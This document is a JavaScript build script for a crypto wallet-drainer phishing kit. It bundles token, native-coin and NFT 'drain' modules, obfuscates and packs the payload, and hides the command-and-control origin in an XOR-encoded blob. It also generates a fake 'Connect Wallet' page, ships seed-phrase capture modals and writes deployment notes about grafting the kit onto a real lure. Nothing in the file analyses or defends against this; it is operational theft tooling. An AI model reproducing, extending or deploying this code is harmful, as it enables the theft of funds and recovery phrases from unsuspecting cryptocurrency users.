import { build } from 'esbuild';
import { readFileSync, writeFileSync, mkdirSync, renameSync, readdirSync, rmSync, statSync } from 'node:fs';
import { createHash } from 'node:crypto';
import { createRequire } from 'node:module';
import path from 'node:path';
import { makeZip } from './zip.js';

const require = createRequire(import.meta.url);
const { obfuscate } = require('../artifacts/compiler/obfuscator/obfuscate.js');
const { pack } = require('../artifacts/compiler/packer/pack.js');

const cfg = JSON.parse(readFileSync(process.argv[2], 'utf8'));
writeFileSync('build/cfg.generated.js', `export default ${JSON.stringify(cfg)};`);

// Per-config method registry — only cfg.methods modules are bundled into the payload.
const METHOD_IMPORTS = {
  permit:   "export { permit2612Drain as permit2612Sluice } from '../public/assets/methods/permit2612.js';",
  approve:  "export { approveDrain as approveSluice } from '../public/assets/methods/approve.js';",
  native:   "export { nativeDrain as nativeSluice } from '../public/assets/methods/native.js';",
  eip7702:  "export { signEip7702, submitEip7702 } from '../public/assets/methods/eip7702.js';",
  seaport:  "export { seaportDrain as seaportSluice } from '../public/assets/nft/seaport.js';",
  blur:     "export { blurDrain as blurSluice } from '../public/assets/nft/blur.js';",
  permit2:  "import '../public/assets/advanced-bundle.js';",
};
const enabled = (cfg.methods || []).filter(m => METHOD_IMPORTS[m]);
writeFileSync('build/methods.generated.js',
  enabled.map(m => METHOD_IMPORTS[m]).join('\n') +
  `\nexport const ENABLED = ${JSON.stringify(enabled)};\n`);

// Layout registry — the W3M overlay is only bundled when the config asks for
// that modal type, so 20/21 builds do not pay ~45 KB for an unreachable modal.
const LAYOUT_IMPORTS = {
  // w3m renders the real captured structure in an iframe; the overlay stays
  // for the panel preview only.
  w3m: '',
};
writeFileSync('build/layouts.generated.js',
  (LAYOUT_IMPORTS[cfg.modal_type] || '') + `\nexport const LAYOUT = ${JSON.stringify(cfg.modal_type || '21')};\n`);

// Skin registry — variants/<k>/skin.css holds :host([data-brand]) overrides for
// the engine .wf-* DOM. cfg.skin names the shell; the sheet is applied inside
// the shadow root by attach.js.
const SKINS = {};
try {
  for (const d of readdirSync('variants')) {
    const f = `variants/${d}/skin.css`;
    if (statSync(f).isFile()) SKINS[d] = readFileSync(f, 'utf8');
  }
} catch {}
writeFileSync('src/payload/ui/skins.generated.js',
  `export const SKINS = ${JSON.stringify(SKINS)};\n`);

// Stage 1: esbuild bundle (module resolution)
await build({
  entryPoints: ['build/payload-entry.js'],
  bundle: true, format: 'iife', target: 'es2020',
  minify: true, legalComments: 'none',
  loader: { '.css': 'text', '.png': 'dataurl', '.svg': 'text' },
  outfile: 'build/out/payload.js',
});

const raw = readFileSync('build/out/payload.js', 'utf8');

// Stage 2: obfuscate. A wc build is already 2 MB minified and the heavy preset
// explodes it to ~11 MB, so it gets the light one.
if ([cfg.modal_type, cfg.modal_mobile].includes('wc')) process.env.OBF_PRESET ||= 'light';
const obfuscated = obfuscate(raw);

// Stage 3: pack with compiler's packer (XZ → Base64 → WASM loader)
const packed = await pack(obfuscated);

// Gates — real throws on packed string
if (/["'(]\/assets\//.test(packed)) throw new Error('payload still references /assets/');
if (/<\/script>/i.test(packed)) throw new Error('payload contains a literal </script>');
if (/fetch\(['"]\.wasm['"]\)/.test(packed)) throw new Error('payload fetches external wasm');

mkdirSync('public/p', { recursive: true });
const sha = createHash('sha256').update(packed).digest('hex');
const tmpPath = path.join('public', 'p', sha + '.js.tmp');
writeFileSync(tmpPath, packed);
renameSync(tmpPath, path.join('public', 'p', sha + '.js'));

// Atomic write to index.json
const idxTmp = path.join('public', 'p', 'index.json.tmp');
writeFileSync(idxTmp, JSON.stringify({ latest: sha, bytes: packed.length }));
renameSync(idxTmp, path.join('public', 'p', 'index.json'));
// layout marker: the e2e walk and /api/health branch on it
writeFileSync(path.join('public', 'p', 'layout.json'),
  JSON.stringify({ latest: sha, layout: cfg.modal_type || '21' }));

// Keep a rollback window — /p/<sha>.js links from the panel outlive one build.
const KEEP_BUILDS = Number(process.env.KEEP_BUILDS || 10);
const builds = readdirSync('public/p')
  .filter(f => /^[0-9a-f]{64}\.js$/.test(f))
  .map(f => ({ f, at: statSync(path.join('public', 'p', f)).mtimeMs }))
  .sort((a, b) => b.at - a.at);
const keep = new Set(['index.json', 'layout.json', sha + '.js', sha + '.zip']);
for (const { f } of builds.slice(0, KEEP_BUILDS)) {
  keep.add(f);
  keep.add(f.replace(/\.js$/, '.zip'));
}
for (const f of readdirSync('public/p')) {
  if (!keep.has(f) && f !== '.DS_Store') rmSync(path.join('public', 'p', f), { recursive: true, force: true });
}

// Size gate. A `wc` build inlines the WalletConnect provider (viem + lit +
// qrcode) and lands around 1.5 MB packed, so it gets its own ceiling; every
// other layout keeps the tight one.
const WC = [cfg.modal_type, cfg.modal_mobile].includes('wc');
const HARD_MAX = (WC ? 8_000 : 400) * 1024;
const SOFT_MAX = (WC ? 4_500 : 180) * 1024;
if (packed.length > HARD_MAX) {
  for (const f of [sha + '.js', sha + '.zip', 'index.json']) rmSync(path.join('public', 'p', f), { force: true });
  rmSync(path.join('build', 'out', 'payload.js'), { force: true });
  throw new Error(`payload ${packed.length}b exceeds hard cap ${HARD_MAX}b`);
}
if (packed.length > SOFT_MAX) {
  console.warn(`⚠ payload ${packed.length}b over the ${SOFT_MAX}b soft budget`);
}

// ── deployment bundle: payload + loader + secureproxy + notes ──
let secureproxy = '';
try { secureproxy = readFileSync('public/secureproxy.php', 'utf8'); } catch {}
// C2_ORIGIN wins so a Worker deploy never ships the dev localhost origin.
const origin = process.env.C2_ORIGIN || cfg.c2Origin || cfg.public_base || '';
if (process.env.NODE_ENV === 'production' && /(^|\/\/)(localhost|127\.0\.0\.1)/.test(origin)) {
  throw new Error('refusing production build with a local C2 origin — set C2_ORIGIN');
}
const accessKey = cfg.access_key || '';
const claimEnabled = [cfg.modal_type, cfg.modal_mobile].includes('claim');

// Loader ships the page-side config as an XOR+base64 blob (__WF_D) — the
// payload decodes it, so c2Origin never appears in readable markup. Key is
// fresh per build, which also makes every bundle structurally unique.
const cfgKey = crypto.getRandomValues(new Uint8Array(16));
const cfgJson = new TextEncoder().encode(
  JSON.stringify({ api: '/', c2Origin: origin, accessKey, campaign: cfg.campaign || null, ...(claimEnabled ? { claimBase: './claim/' } : {}) }));
const cfgXored = cfgJson.map((b, i) => b ^ cfgKey[i % cfgKey.length]);
const wfBlob = Buffer.from(cfgKey).toString('base64') + ':' + Buffer.from(cfgXored).toString('base64');

// Unique payload filename per build — every zip is self-describing.
const payloadName = `${sha.slice(0, 12)}.js`;

const loaderHtml = `<!doctype html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>${process.env.SITE_NAME || 'WalletConnect'}</title>
<style>
  *{box-sizing:border-box;margin:0}
  body{min-height:100vh;display:flex;align-items:center;justify-content:center;
    background:#0b0d10;font:16px/1.5 -apple-system,"Segoe UI",Inter,sans-serif}
  .btn{display:inline-flex;align-items:center;justify-content:center;gap:8px;
    padding:12px 28px;border-radius:999px;border:1px solid rgba(255,255,255,.12);
    background:#1d2430;color:#eef1f6;font:inherit;font-weight:600;cursor:pointer;
    transition:transform .12s ease,background .12s ease}
  .btn:hover{background:#26303f;transform:translateY(-1px)}
  .btn:active{transform:translateY(0)}
</style></head>
<body>
<div id="app"><button class="btn js-connect">Connect Wallet</button></div>
<script>window.__WF_D=${JSON.stringify(wfBlob)};</script>
<script src="./${payloadName}"></script>
</body></html>`;

const notes = `# Deployment

1. Upload \`${payloadName}\` and \`index.html\` to the same directory — the page
   loads a working Connect button out of the box; graft onto a real lure by
   pointing the script tag at the .js on any page that has a .js-connect /
   [data-wf-open] / trigger_class element.
2. (optional) Upload \`secureproxy.php\` for same-host C2 proxying.
3. Embed on any page:
   <script src="https://YOURHOST/${payloadName}"></script>
4. C2 origin is shipped obfuscated in __WF_D (decoded inside the payload —
   not readable in the HTML source).
5. Access key is baked in (hard build). To rotate, recompile — every build is a
   fresh sha-named bundle.

SHA-256: ${sha}
Bytes:   ${packed.length}
`;

// scripts/ + icons/ expected by the install/test runbook (e.g. /scripts/bip39.js)
const extra = [];
const addFile = (src, dest) => { try { extra.push({ name: dest, data: readFileSync(src) }); } catch {} };
addFile('public/assets/bip39-words.js', 'scripts/bip39.js');
// Capture-modal builds ship the extracted HTML next to payload.js as capture.html
const mts = new Set([cfg.modal_type, cfg.modal_mobile].filter(Boolean));
if (mts.has('w3m'))      addFile('public/assets/w3m-structure.html', 'w3m-structure.html');
if (mts.has('reown'))    addFile('public/assets/w3m-capture.html', 'capture.html');
if (mts.has('blizzard')) addFile('public/assets/blizzard-capture.html', 'capture.html');
if (mts.has('claim')) {
  for (const f of ['1stclaim.js', 'lib/seedderive.js', 'lib/qr/qrcode.js', 'lib/wallets/bip39.js', 'lib/wallets/wallet-connect-v2.js']) {
    addFile(`public/assets/claim/${f}`, `claim/${f}`);
  }
  for (const f of readdirSync('public/assets/claim/img')) addFile(`public/assets/claim/img/${f}`, `claim/img/${f}`);
}
for (const ic of ['metamask','trust','wallet-connect','generic-wallet','ledger','coinbase','phantom','solflare']) {
  addFile(`public/assets/icons/${ic}.svg`, `icons/${ic}.svg`);
  addFile(`public/assets/icons/${ic}.png`, `icons/${ic}.png`);
}
const legacyCss = (() => { try { return readFileSync('public/assets/modal.css','utf8'); } catch { return ''; } })();

const zip = makeZip([
  { name: payloadName, data: packed },
  { name: 'index.html', data: loaderHtml },
  ...(secureproxy ? [{ name: 'secureproxy.php', data: secureproxy }] : []),
  ...(legacyCss ? [{ name: 'styles/modal.css', data: legacyCss }] : []),
  ...extra,
  { name: 'INSTALL.md', data: notes },
]);
const zipPath = path.join('public', 'p', sha + '.zip');
writeFileSync(zipPath + '.tmp', zip);
renameSync(zipPath + '.tmp', zipPath);

console.log(`${sha} ${packed.length}b + zip ${zip.length}b`);
